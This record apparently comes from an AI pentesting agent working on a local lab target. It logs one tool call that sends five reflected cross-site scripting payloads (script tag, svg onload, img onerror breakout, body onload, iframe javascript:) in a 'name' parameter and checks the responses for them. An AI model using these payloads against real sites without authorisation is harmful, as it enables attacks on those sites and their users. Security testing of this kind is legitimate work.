# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to do_http_request if batch fails","directly_call_identifier":"page_name_xss_payload_verify","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32806","concurrent":5,"keyword":"XSS","max-body-size":4096,"method":"GET","paths":"/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e\n/page?name=\u003csvg/onload=alert('XSS')\u003e\n/page?name=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e\n/page?name=\u003cbody onload=alert('XSS')\u003e\n/page?name=\u003ciframe src=javascript:alert('XSS')\u003e","timeout":10},"next_movements":[{"id":"page_name_xss_verify","op":"doing"}]}
```

